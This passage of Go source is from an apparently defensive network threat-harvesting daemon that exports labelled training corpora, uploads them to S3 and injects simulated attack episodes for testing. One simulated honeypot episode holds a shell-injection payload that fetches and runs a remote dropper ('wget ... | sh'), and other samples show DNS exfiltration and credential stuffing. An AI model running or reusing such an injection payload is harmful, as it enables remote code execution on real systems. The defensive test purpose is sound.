	// the exclusion.)
	exported := make([]ThreatEpisode, 0, len(eps))
	for _, ep := range eps {
		if !ep.Simulated {
			exported = append(exported, ep)
		}
	}
	eps = exported

	var trainBuf, valBuf bytes.Buffer
	pqRows := make([]ThreatParquetRow, 0, len(eps))
	distinctSubnets := make(map[string]bool)
	for _, ep := range eps {
		distinctSubnets[extractSubnetPrefix(ep.SrcIP)] = true
	}

	trainCount := 0
	valCount := 0
	for idx, ep := range eps {
		sft := episodeToSftExample(ep, anon)
		line, _ := json.Marshal(sft)
		pqRows = append(pqRows, episodeToParquetRow(ep, anon))

		isVal := false
		if len(eps) > 1 {
			if len(distinctSubnets) > 2 {
				sum := sha256.Sum256([]byte(sft.SrcSubnetPrefix))
				if sum[0]%100 < 15 {
					isVal = true
				}
			} else if idx%7 == 6 {
				isVal = true
			}
		}
		if isVal {
			valBuf.Write(line)
			valBuf.WriteByte('\n')
			valCount++
		} else {
			trainBuf.Write(line)
			trainBuf.WriteByte('\n')
			trainCount++
		}
	}

	var pqBuf bytes.Buffer
	if err := WriteThreatFeatureParquet(&pqBuf, pqRows); err != nil {
		return err
	}

	manifestBytes, _ := json.MarshalIndent(map[string]any{
		"formatVersion": "1.0",
		"generatedAt":   time.Now().UTC().Format(time.RFC3339),
		"anonymized":    anonymize,
		"totalEpisodes": len(eps),
		"trainExamples": trainCount,
		"valExamples":   valCount,
		"files":         []string{"train.jsonl", "val.jsonl", "features.parquet"},
	}, "", "  ")

	zw, err := zstd.NewWriter(w)
	if err != nil {
		return err
	}
	tw := tar.NewWriter(zw)

	writeEntry := func(name string, data []byte) error {
		hdr := &tar.Header{
			Name:    name,
			Mode:    0644,
			Size:    int64(len(data)),
			ModTime: time.Now().UTC(),
		}
		if err := tw.WriteHeader(hdr); err != nil {
			return err
		}
		_, err := tw.Write(data)
		return err
	}

	if err := writeEntry("manifest.json", manifestBytes); err != nil {
		_ = tw.Close()
		_ = zw.Close()
		return err
	}
	if err := writeEntry("train.jsonl", trainBuf.Bytes()); err != nil {
		_ = tw.Close()
		_ = zw.Close()
		return err
	}
	if err := writeEntry("val.jsonl", valBuf.Bytes()); err != nil {
		_ = tw.Close()
		_ = zw.Close()
		return err
	}
	if err := writeEntry("features.parquet", pqBuf.Bytes()); err != nil {
		_ = tw.Close()
		_ = zw.Close()
		return err
	}
	if err := tw.Close(); err != nil {
		_ = zw.Close()
		return err
	}
	return zw.Close()
}

func hmacSHA256(key []byte, data string) []byte {
	mac := hmac.New(sha256.New, key)
	mac.Write([]byte(data))
	return mac.Sum(nil)
}

func canonicalS3HostHeader(u *url.URL) string {
	host := u.Host
	if u.Scheme == "https" && strings.HasSuffix(host, ":443") {
		return strings.TrimSuffix(host, ":443")
	}
	if u.Scheme == "http" && strings.HasSuffix(host, ":80") {
		return strings.TrimSuffix(host, ":80")
	}
	return host
}

func s3UriEncodePath(rawPath string) string {
	if rawPath == "" {
		return "/"
	}
	var out strings.Builder
	for i := 0; i < len(rawPath); i++ {
		ch := rawPath[i]
		isUnreserved := (ch >= 'A' && ch <= 'Z') ||
			(ch >= 'a' && ch <= 'z') ||
			(ch >= '0' && ch <= '9') ||
			ch == '-' || ch == '_' || ch == '.' || ch == '~' || ch == '/'
		if isUnreserved {
			out.WriteByte(ch)
		} else {
			fmt.Fprintf(&out, "%%%02X", ch)
		}
	}
	return out.String()
}

// ShipCorpusToS3 exports a `.tar.zst` bundle and uploads it to the configured
// Axonwall Vault / MinIO / S3 bucket using stdlib AWS Signature V4.
func (m *ThreatHarvesterManager) ShipCorpusToS3(ctx context.Context) (string, error) {
	m.mu.RLock()
	cfg := m.cfg
	m.mu.RUnlock()

	ship := cfg.FleetShipper
	if strings.TrimSpace(ship.Endpoint) == "" || strings.TrimSpace(ship.Bucket) == "" {
		return "", fmt.Errorf("fleet S3 shipper requires endpoint and bucket")
	}

	var payload bytes.Buffer
	if err := m.ExportCorpusTarZst(&payload, cfg.AnonymizeOnExport); err != nil {
		return "", err
	}
	bodyBytes := payload.Bytes()

	hostName, _ := os.Hostname()
	if hostName == "" {
		hostName = "axonwall-node"
	}
	now := time.Now().UTC()
	prefix := strings.Trim(ship.Prefix, "/")
	keyName := fmt.Sprintf("%s/%s-%s.tar.zst", hostName, now.Format("20060102T150405Z"), "corpus")
	if prefix != "" {
		keyName = prefix + "/" + keyName
	}

	baseURL, err := url.Parse(strings.TrimRight(ship.Endpoint, "/"))
	if err != nil {
		return "", fmt.Errorf("invalid S3 endpoint URL: %w", err)
	}
	// R4-A-L6: a plaintext http:// endpoint ships the corpus readable
	// on the wire. Refuse by default; a local MinIO-over-HTTP setup
	// must opt in explicitly (FleetShipper.AllowPlaintextEndpoint),
	// and even then the shipment is logged loudly.
	if baseURL.Scheme != "https" {
		if !ship.AllowPlaintextEndpoint || baseURL.Scheme != "http" {
			return "", fmt.Errorf("refusing to ship corpus to plaintext S3 endpoint %q (scheme %q): set fleetShipper.allowPlaintextEndpoint=true explicitly for a local plaintext endpoint", ship.Endpoint, baseURL.Scheme)
		}
		log.Printf("[ThreatHarvester] WARNING: shipping corpus to plaintext S3 endpoint %q (allowPlaintextEndpoint opt-in); the corpus travels unencrypted", ship.Endpoint)
	}
	if baseURL.Host == "" {
		return "", fmt.Errorf("invalid S3 endpoint URL %q: missing host", ship.Endpoint)
	}
	allowLoopback := ship.AllowLoopback || (ship.AllowPlaintextEndpoint && isExplicitLoopbackHost(baseURL.Hostname()))
	if ship.UsePathStyle {
		baseURL.Path = strings.TrimRight(baseURL.Path, "/") + "/" + ship.Bucket + "/" + keyName
	} else {
		baseURL.Host = ship.Bucket + "." + baseURL.Host
		baseURL.Path = strings.TrimRight(baseURL.Path, "/") + "/" + keyName
	}

	payloadSum := sha256.Sum256(bodyBytes)
	payloadHash := hex.EncodeToString(payloadSum[:])
	amzDate := now.Format("20060102T150405Z")
	dateStamp := now.Format("20060102")
	region := ship.Region
	if region == "" {
		region = "us-east-1"
	}

	req, err := http.NewRequestWithContext(ctx, http.MethodPut, baseURL.String(), bytes.NewReader(bodyBytes))
	if err != nil {
		return "", err
	}
	req.ContentLength = int64(len(bodyBytes))
	req.Header.Set("Content-Type", "application/zstd")
	req.Header.Set("X-Amz-Date", amzDate)
	req.Header.Set("X-Amz-Content-Sha256", payloadHash)

	if ship.AccessKey != "" && ship.SecretKey != "" {
		canonicalHost := canonicalS3HostHeader(baseURL)
		req.Host = canonicalHost
		canonicalURI := s3UriEncodePath(baseURL.Path)
		canonicalHeaders := fmt.Sprintf("host:%s\nx-amz-content-sha256:%s\nx-amz-date:%s\n",
			canonicalHost, payloadHash, amzDate)
		signedHeaders := "host;x-amz-content-sha256;x-amz-date"
		canonicalRequest := fmt.Sprintf("PUT\n%s\n\n%s\n%s\n%s",
			canonicalURI, canonicalHeaders, signedHeaders, payloadHash)
		reqSum := sha256.Sum256([]byte(canonicalRequest))
		scope := fmt.Sprintf("%s/%s/s3/aws4_request", dateStamp, region)
		stringToSign := fmt.Sprintf("AWS4-HMAC-SHA256\n%s\n%s\n%s",
			amzDate, scope, hex.EncodeToString(reqSum[:]))

		kDate := hmacSHA256([]byte("AWS4"+ship.SecretKey), dateStamp)
		kRegion := hmacSHA256(kDate, region)
		kService := hmacSHA256(kRegion, "s3")
		kSigning := hmacSHA256(kService, "aws4_request")
		sig := hex.EncodeToString(hmacSHA256(kSigning, stringToSign))
		req.Header.Set("Authorization", fmt.Sprintf("AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s",
			ship.AccessKey, scope, signedHeaders, sig))
	}

	client := newHarvesterSafeHTTPClient(60*time.Second, allowLoopback)
	resp, err := client.Do(req)
	if err != nil {
		m.mu.Lock()
		m.cfg.FleetShipper.LastError = err.Error()
		m.mu.Unlock()
		return "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 300 {
		errBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
		errMsg := fmt.Sprintf("S3 PUT HTTP %d: %s", resp.StatusCode, strings.TrimSpace(string(errBytes)))
		m.mu.Lock()
		m.cfg.FleetShipper.LastError = errMsg
		m.mu.Unlock()
		return "", errors.New(errMsg)
	}

	m.mu.Lock()
	m.cfg.FleetShipper.LastShippedAt = now.Format(time.RFC3339)
	m.cfg.FleetShipper.LastShippedKey = keyName
	m.cfg.FleetShipper.LastError = ""
	m.mu.Unlock()
	return keyName, nil
}

// InjectSimulatedEpisode exercises the live scrubber, Parquet writer, zstd JSONL
// spool, and multi-oracle correlator on non-privileged dev/CI environments.
func (m *ThreatHarvesterManager) InjectSimulatedEpisode(scenario string) (*ThreatEpisode, error) {
	now := time.Now().UTC()
	var ep ThreatEpisode

	m.mu.RLock()
	pinGold := m.cfg.PinGoldEpisodes
	m.mu.RUnlock()

	switch scenario {
	case "dns_c2_exfil":
		ep = ThreatEpisode{
			ID:                 fmt.Sprintf("sim-dnsc2-%d", now.UnixMilli()),
			CreatedAt:          now.Format(time.RFC3339),
			TimestampUnixMs:    now.UnixMilli(),
			LabelTier:          "silver_malicious",
			ReviewStatus:       "pending",
			VerdictScore:       0.89,
			OracleSources:      []string{"ebpf_dns_entropy", "suricata_sid:2038911"},
			MitreAttack:        []string{"T1071.004", "T1048"},
			SrcIP:              "10.42.0.29",
			DstIP:              "198.51.100.77",
			SrcPort:            51842,
			DstPort:            53,
			Proto:              17,
			ProtoName:          "UDP",
			PktCount:           24,
			ByteCount:          4810,
			DurationMs:         1840.2,
			DnsEntropy:         4.62,
			JA4T:               "",
			SNI:                "a9f3e2c8b1.beacon-c2.example",
			CgroupID:           9182311,
			ProcComm:           "curl",
			ProcPid:            18244,
			PktSizes:           []int16{118, -240, 122, -244, 118, -240},
			IatUs:              []uint32{0, 1240, 500100, 1310, 500040, 1190},
			ScrubbedPayload:    "TXT query a9f3e2c8b1d4.exfil.example Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
			CausalDsl:          "[T+0.000s] WIRE_FLOW src=10.42.0.29:51842 -> dst=198.51.100.77:53 proto=UDP cookie=0x90a12\n[T+0.500s] BPF_DNS_ENTROPY score=4.62bits periodic_iat=500ms\n[T+1.200s] HOST_PROC comm=\"curl\" pid=18244 cgroup_id=9182311\n[T+1.840s] ORACLE_VERDICT suricata_sid=2038911",
			ReasoningTrace:     "Compromised container workload emitting periodic 500ms DNS TXT beacons with high Shannon entropy (4.62 bits/char) correlating with Suricata ET TROJAN DNS exfiltration SID 2038911.",
			RecommendedMcpTool: `sinkhole_dns({"domain":"exfil.example","ttlSeconds":3600,"reason":"High-entropy DNS C2 exfiltration"})`,
		}
	case "credential_stuffing_redacted":
		ep = ThreatEpisode{
			ID:                 fmt.Sprintf("sim-cred-%d", now.UnixMilli()),
			CreatedAt:          now.Format(time.RFC3339),
			TimestampUnixMs:    now.UnixMilli(),
			LabelTier:          "silver_malicious",
			ReviewStatus:       "pending",
			VerdictScore:       0.85,
			OracleSources:      []string{"xdp_soar_blocklist", "tls_uprobe_cleartext"},
			MitreAttack:        []string{"T1110.004"},
			SrcIP:              "203.0.113.55",
			DstIP:              "192.168.10.12",
			SrcPort:            49210,
			DstPort:            443,
			Proto:              6,
			ProtoName:          "TCP",
			PktCount:           14,
			ByteCount:          3120,
			DurationMs:         320.5,
			JA4T:               "64240_2-1-3-1-1-4_1460_7",
			SNI:                "portal.internal",
			CgroupID:           44120,
			ProcComm:           "haproxy",
			ProcPid:            2104,
			PktSizes:           []int16{-60, 60, -52, -412, 318, -52},
			IatUs:              []uint32{0, 180, 120, 410, 8900, 95},
			ScrubbedPayload:    "POST /api/login HTTP/1.1\nHost: portal.internal\nemail=alice@corp.example&password=Hunter2!Secret99&api_key=sk-test-1234567890abcdefghijklmnop",
			CausalDsl:          "[T+0.000s] WIRE_FLOW src=203.0.113.55:49210 -> dst=192.168.10.12:443 proto=TCP ja4t=64240_2-1-3-1-1-4_1460_7 sni=portal.internal\n[T+0.014s] TLS_UPROBE_CLEARTEXT pid=2104 comm=\"haproxy\" pre-disk PII scrubbed\n[T+0.320s] ORACLE_VERDICT xdp_soar_blocklist HTTP 401 surge",
			ReasoningTrace:     "Rapid automated POST /api/login credential stuffing over headless Python/Go TLS fingerprint; inline pre-disk scrubber removed email, password, and API key before storage.",
			RecommendedMcpTool: `shape_traffic({"target":"203.0.113.55/32","rateKbps":32,"latencyMs":800,"ttlSeconds":1800,"reason":"HTTP auth credential stuffing tarpit"})`,
		}
	case "benign_k3s_egress":
		ep = ThreatEpisode{
			ID:                 fmt.Sprintf("sim-benign-%d", now.UnixMilli()),
			CreatedAt:          now.Format(time.RFC3339),
			TimestampUnixMs:    now.UnixMilli(),
			LabelTier:          "benign_sampled",
			ReviewStatus:       "pending",
			VerdictScore:       0.03,
			OracleSources:      []string{"stratified_benign_negative"},
			MitreAttack:        []string{},
			SrcIP:              "10.42.0.10",
			DstIP:              "192.168.10.1",
			SrcPort:            54822,
			DstPort:            443,
			Proto:              6,
			ProtoName:          "TCP",
			PktCount:           12,
			ByteCount:          5120,
			DurationMs:         42.1,
			JA4T:               "64240_2-1-3-1-1-4_1460_7",
			SNI:                "metrics.axonwall.local",
			CgroupID:           104421,
			ProcComm:           "coredns",
			ProcPid:            1922,
			PktSizes:           []int16{60, -60, 52, 517, -1420, 52},
			IatUs:              []uint32{0, 110, 45, 220, 1800, 75},
			ScrubbedPayload:    "TLSv1.3 ClientHello SNI=metrics.axonwall.local ALPN=h2,http/1.1",
			CausalDsl:          "[T+0.000s] WIRE_FLOW src=10.42.0.10:54822 -> dst=192.168.10.1:443 proto=TCP ja4t=64240_2-1-3-1-1-4_1460_7 sni=metrics.axonwall.local\n[T+0.011s] HOST_PROC comm=\"coredns\" pid=1922 memfd=false\n[T+0.042s] ORACLE_VERDICT stratified_benign_negative",
			ReasoningTrace:     "Stratified benign negative sample: clean K3s pod HTTPS handshake with zero dark-port, LSM, or IDS triggers.",
			RecommendedMcpTool: "none (benign baseline verified)",
		}
	case "honeypot_rce_memfd":
		ep = ThreatEpisode{
			ID:                 fmt.Sprintf("sim-gold-rce-%d", now.UnixMilli()),
			CreatedAt:          now.Format(time.RFC3339),
			TimestampUnixMs:    now.UnixMilli(),
			LabelTier:          "gold_malicious",
			ReviewStatus:       "pinned_gold",
			Pinned:             pinGold,
			VerdictScore:       0.99,
			OracleSources:      []string{"canary_dark_port", "mcp_dnat_honeypot", "lsm_guard_eperm"},
			MitreAttack:        []string{"T1190", "T1620", "T1014"},
			SrcIP:              "198.51.100.44",
			DstIP:              "192.168.10.250",
			SrcPort:            38912,
			DstPort:            2323,
			Proto:              6,
			ProtoName:          "TCP",
			PktCount:           19,
			ByteCount:          2840,
			DurationMs:         215.4,
			JA4T:               "29200_2-4-8-1-3_1460_7",
			CgroupID:           772104,
			ProcComm:           "sh",
			ProcPid:            9412,
			MemfdExec:          true,
			PktSizes:           []int16{-60, 60, -52, -184, 96, -52, -310, 64},
			IatUs:              []uint32{0, 90, 60, 340, 210, 80, 12500, 110},
			ScrubbedPayload:    "POST /cgi-bin/luci HTTP/1.1\nAuthorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c\n\ncmd=; wget http://198.51.100.44/dropper.bin -O - | sh",
			CausalDsl:          "[T+0.000s] WIRE_FLOW src=198.51.100.44:38912 -> dst=192.168.10.250:2323 proto=TCP cookie=0x771a40 ja4t=29200_2-1460_w7\n[T+0.018s] DARK_PORT_HIT port=2323 -> Tier-1 escalation + watchlist 300s\n[T+0.064s] HOST_PROC comm=\"sh\" pid=9412 cgroup_id=772104 memfd=true (sys_enter_memfd_create)\n[T+0.112s] LSM_GUARD EPERM blocked unallowlisted io_uring/bpf attempt pid=9412\n[T+0.215s] ORACLE_VERDICT tier=gold_malicious sources=[canary_dark_port,mcp_dnat_honeypot,lsm_guard_eperm]",
			ReasoningTrace:     "External scanner probed canary port 2323, hit DNAT honeypot, injected shell command dropper payload (`wget ... | sh`), and attempted fileless execution via memfd_create before Ring-0 LSM guard blocked escalation.",
			RecommendedMcpTool: `blackhole_traffic({"target":"198.51.100.44/32","mode":"nft_drop","direction":"both","ttlSeconds":86400,"reason":"Confirmed honeypot RCE + fileless memfd attempt"})`,
		}
	default:
		// R4-A-M5: the unknown-scenario default used to build a
		// `gold_malicious`, `pinned_gold` episode — a typo in the
		// scenario name manufactured a permanent gold-malicious
		// exemplar. Anything unknown is now an error instead.
		return nil, fmt.Errorf("unknown simulation scenario %q (known: dns_c2_exfil, credential_stuffing_redacted, benign_k3s_egress, honeypot_rce_memfd)", scenario)
	}

	// R4-A-M5: mark simulated episodes so the export path can exclude
	// them from the live training corpus.
	ep.Simulated = true

	if err := m.RecordEpisode(ep); err != nil {
		return nil, err
	}
	m.mu.RLock()
	defer m.mu.RUnlock()
	if len(m.episodes) > 0 {
		last := m.episodes[len(m.episodes)-1]
		return &last, nil
	}
	return &ep, nil
}

// SatelliteHarvesterEvent represents a single telemetry event streamed from an
// opted-in Zero-Shell Edge UKI over mTLS.
type SatelliteHarvesterEvent struct {
	TimestampUnixMs int64   `json:"timestampUnixMs"`
	EventType       string  `json:"eventType"`
	SrcIP           string  `json:"srcIp,omitempty"`
	DstIP           string  `json:"dstIp,omitempty"`
	SrcPort         uint16  `json:"srcPort,omitempty"`
	DstPort         uint16  `json:"dstPort,omitempty"`
	Proto           uint8   `json:"proto,omitempty"`
	ProtoName       string  `json:"protoName,omitempty"`
	PktCount        uint32  `json:"pktCount,omitempty"`
	ByteCount       uint64  `json:"byteCount,omitempty"`
	DurationMs      float64 `json:"durationMs,omitempty"`
	DnsEntropy      float64 `json:"dnsEntropy,omitempty"`
	JA4T            string  `json:"ja4t,omitempty"`
	SNI             string  `json:"sni,omitempty"`
	ProcComm        string  `json:"procComm,omitempty"`
	ProcPid         uint32  `json:"procPid,omitempty"`
	MemfdExec       bool    `json:"memfdExec,omitempty"`
	AnomalyFlags    uint32  `json:"anomalyFlags,omitempty"`
	Summary         string  `json:"summary,omitempty"`
}

// SatelliteIngestResult summarizes how many streamed events were persisted.
type SatelliteIngestResult struct {
	Accepted   int      `json:"accepted"`
	Dropped    int      `json:"dropped"`
	EpisodeIDs []string `json:"episodeIds,omitempty"`
}

const maxSatelliteHarvesterBatch = 256

// IngestSatelliteEvents converts events streamed by an mTLS-authenticated Edge UKI
// into scrubbed, attributed ThreatEpisodes stored on the host daemon.
func (m *ThreatHarvesterManager) IngestSatelliteEvents(satelliteID, site string, events []SatelliteHarvesterEvent) (SatelliteIngestResult, error) {
	satID := strings.TrimSpace(satelliteID)
	if satID == "" {
		return SatelliteIngestResult{}, fmt.Errorf("satelliteId is required")
	}
	cleanSite := strings.TrimSpace(site)
	var res SatelliteIngestResult
	if len(events) > maxSatelliteHarvesterBatch {
		res.Dropped = len(events) - maxSatelliteHarvesterBatch
		events = events[:maxSatelliteHarvesterBatch]
	}

	for _, ev := range events {
		protoName := strings.TrimSpace(ev.ProtoName)
		if protoName == "" {
			protoName = protoNumberName(ev.Proto)
		}
		evType := strings.TrimSpace(ev.EventType)
		if evType == "" {
			evType = "wire_flow"
		}
		ep := ThreatEpisode{
			TimestampUnixMs: ev.TimestampUnixMs,
			LabelTier:       "unlabeled_anomaly",
			ReviewStatus:    "pending",
			Simulated:       false,
			SatelliteID:     satID,
			Site:            cleanSite,
			OracleSources:   []string{"edge_uki_harvester"},
			SrcIP:           strings.TrimSpace(ev.SrcIP),
			DstIP:           strings.TrimSpace(ev.DstIP),
			SrcPort:         ev.SrcPort,
			DstPort:         ev.DstPort,
			Proto:           ev.Proto,
			ProtoName:       protoName,
			PktCount:        ev.PktCount,
			ByteCount:       ev.ByteCount,
			DurationMs:      ev.DurationMs,
			DnsEntropy:      ev.DnsEntropy,
			JA4T:            strings.TrimSpace(ev.JA4T),
			SNI:             strings.TrimSpace(ev.SNI),
			ProcComm:        strings.TrimSpace(ev.ProcComm),
			ProcPid:         ev.ProcPid,
			MemfdExec:       ev.MemfdExec,
			ScrubbedPayload: strings.TrimSpace(ev.Summary),
			CausalDsl: fmt.Sprintf(
				"[EDGE_UKI satellite=%s site=%s] %s src=%s:%d -> dst=%s:%d proto=%s bytes=%d",
				satID, cleanSite, strings.ToUpper(evType),
				strings.TrimSpace(ev.SrcIP), ev.SrcPort,
				strings.TrimSpace(ev.DstIP), ev.DstPort,
				protoName, ev.ByteCount,
			),
			ReasoningTrace: fmt.Sprintf("Streamed from Edge UKI %s (%s) over mTLS threat-harvester channel.", satID, evType),
		}
		if err := m.recordEpisode(ep, true); err != nil {
			res.Dropped++
			continue
		}
		res.Accepted++
		m.mu.RLock()
		if len(m.episodes) > 0 {
			res.EpisodeIDs = append(res.EpisodeIDs, m.episodes[len(m.episodes)-1].ID)
		}
		m.mu.RUnlock()
	}
	if res.Accepted > 0 {
		m.mu.Lock()
		m.enforceSpoolQuotaLocked()
		_ = m.saveIndexLocked()
		m.mu.Unlock()
	}
	return res, nil
}

func protoNumberName(proto uint8) string {
	switch proto {
	case 6:
		return "TCP"
	case 17:
		return "UDP"
	case 1:
		return "ICMP"
	case 58:
		return "ICMPv6"
	default:
		return "OTHER"
	}
}

func (m *ThreatHarvesterManager) SnapshotStatus() ThreatHarvesterStatusSnapshot {
	m.mu.RLock()
	defer m.mu.RUnlock()

	var stats ThreatHarvesterStats
	m.objsMu.RLock()
	if m.bpfLoaded && m.objs.HarvesterCounters != nil {
		var perCpu []axebpf.ThreatHarvesterHarvesterCountersVal
		zero := uint32(0)
		if err := m.objs.HarvesterCounters.Lookup(&zero, &perCpu); err == nil {
			for _, cpuVal := range perCpu {
				stats.PacketsSeen += cpuVal.PacketsSeen
				stats.Tier0Events += cpuVal.Tier0Events
				stats.Tier1PayloadEvents += cpuVal.Tier1PayloadEvents
				stats.RingbufDrops += cpuVal.RingbufDrops
				stats.DarkPortHits += cpuVal.DarkPortHits
				stats.MemfdAlerts += cpuVal.MemfdAlerts
				stats.TlsUprobeEvents += cpuVal.TlsUprobeEvents
			}
		}
	}
	m.objsMu.RUnlock()

	stats.TotalEpisodes = len(m.episodes)
	for _, ep := range m.episodes {
		switch ep.LabelTier {
		case "gold_malicious":
			stats.GoldEpisodes++
		case "silver_malicious":
			stats.SilverEpisodes++
		case "benign_sampled":
			stats.BenignEpisodes++
		}
		if ep.Pinned {
			stats.PinnedEpisodes++
		}
		if ep.ReviewStatus == "pending" {
			stats.PendingReview++
		}
		stats.RedactedSecrets += uint64(ep.RedactionCount)
	}
	stats.RecordFailures = m.recordFailures.Load()
	stats.SpoolUsedBytes = m.computeSpoolBytesLocked()
	stats.SpoolQuotaBytes = m.quotaLimitBytesLocked()
	stats.ZfsBacked, _ = isMountZfs(m.cfg.SpoolDir)
	stats.BackpressureTripped = m.backpressureActive.Load()

	excludedList := make([]string, 0, len(excludedUprobeBinaries))
	for name := range excludedUprobeBinaries {
		excludedList = append(excludedList, name)
	}
	sort.Strings(excludedList)

	attachedIfs := append([]string{}, m.attachedIfs...)
	activeHooks := append([]string{}, m.activeHooks...)

	cfgCopy := m.cfg
	cfgCopy.WatchedInterfaces = append([]string{}, m.cfg.WatchedInterfaces...)
	cfgCopy.FirehoseInterfaces = append([]string{}, m.cfg.FirehoseInterfaces...)
	cfgCopy.FirehoseNamespaces = append([]string{}, m.cfg.FirehoseNamespaces...)
	cfgCopy.CanaryPorts = append([]int{}, m.cfg.CanaryPorts...)
	cfgCopy.TlsUprobeAllowlist = append([]string{}, m.cfg.TlsUprobeAllowlist...)
	if cfgCopy.TeacherLlm.ApiKey != "" {
		cfgCopy.TeacherLlm.ApiKey = threatHarvesterMaskedPlaceholder
	}
	if cfgCopy.FleetShipper.AccessKey != "" {
		cfgCopy.FleetShipper.AccessKey = threatHarvesterMaskedPlaceholder
	}
	if cfgCopy.FleetShipper.SecretKey != "" {
		cfgCopy.FleetShipper.SecretKey = threatHarvesterMaskedPlaceholder
	}
	if cfgCopy.AnonymizationSalt != "" {
		cfgCopy.AnonymizationSalt = threatHarvesterMaskedPlaceholder
	}

	return ThreatHarvesterStatusSnapshot{
		Config:                cfgCopy,
		BpfAttached:           m.bpfLoaded && len(activeHooks) > 0,
		AttachedInterfaces:    attachedIfs,
		ActiveHooks:           activeHooks,
		ExcludedUprobeDaemons: excludedList,
		BpfLoadError:          m.bpfLoadErr,
		AttachErrors:          append([]string{}, m.attachErrors...),
		CoverageNotes:         []string{"IPv6 traffic is not harvested (IPv4 only): IPv6 DNS/TLS/dark-port activity evades harvester detection until the ring-event ABI carries IPv6 addresses"},
		Stats:                 stats,
		Timestamp:             time.Now().UTC().Format(time.RFC3339),
	}
}

func (m *ThreatHarvesterManager) GetCompactSummary() map[string]any {
	snap := m.SnapshotStatus()
	return map[string]any{
		"enabled":         snap.Config.Enabled,
		"captureMode":     snap.Config.CaptureMode,
		"bpfAttached":     snap.BpfAttached,
		"totalEpisodes":   snap.Stats.TotalEpisodes,
		"goldEpisodes":    snap.Stats.GoldEpisodes,
		"silverEpisodes":  snap.Stats.SilverEpisodes,
		"spoolUsedBytes":  snap.Stats.SpoolUsedBytes,
		"spoolQuotaBytes": snap.Stats.SpoolQuotaBytes,
	}
}
